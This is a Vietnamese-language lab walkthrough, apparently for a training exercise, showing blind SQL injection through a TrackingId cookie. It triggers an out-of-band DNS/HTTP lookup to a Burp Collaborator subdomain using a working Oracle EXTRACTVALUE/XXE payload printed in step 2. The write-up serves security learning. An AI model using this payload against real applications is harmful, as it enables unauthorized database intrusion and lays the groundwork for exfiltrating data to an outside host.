# **Lab 16: Blind SQL injection — Out-of-band interaction (Burp Collaborator)**
**Mục tiêu:**\
Khai thác lỗ hổng SQL Injection dạng *blind* để gây ra một tương tác ngoài băng thông (out-of-band interaction) — cụ thể là một DNS lookup tới Burp Collaborator — và dùng hành động đó để chứng minh lỗ hổng.


![Screenshot 1](./images/Picture1.png)

---

### **Bước 1 — Bắt request chứa cookie TrackingId**
- Mở Burp → Intercept → truy cập trang chủ ứng dụng.
- Khi Burp bắt request, chọn request đó để sửa.


![Screenshot 2](./images/Picture2.png)

---
### **Bước 2 — Thay đổi cookie TrackingId bằng payload gây tương tác ra Collaborator**
Chèn payload SQL + XML-based EXTRACTVALUE (ví dụ cho Oracle) — payload sau sẽ ép DB thực hiện truy vấn tới subdomain của Burp Collaborator.

Payload mẫu:

x' UNION SELECT EXTRACTVALUE(

`  `xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [

`    `<!ENTITY % remote SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN/">

`    `%remote;

`  `]>'),

`  `'/l'

) FROM dual—-
### **Bước 3 — Gửi request đã sửa**
- Sau khi thay cookie TrackingId bằng payload chứa subdomain Collaborator, forward request từ Burp tới server ứng dụng.


![Screenshot 3](./images/Picture3.png)

---
### **Bước 4 — Kiểm tra Burp Collaborator**
- Quay lại Burp → Collaborator → Poll for interactions (hoặc monitor pane).
- Khi server ứng dụng thực thi payload sẽ có 1 DNS lookup/HTTP request tới subdomain của Collaborator — Burp sẽ ghi nhận interaction.


![Screenshot 4](./images/Picture4.png)

---
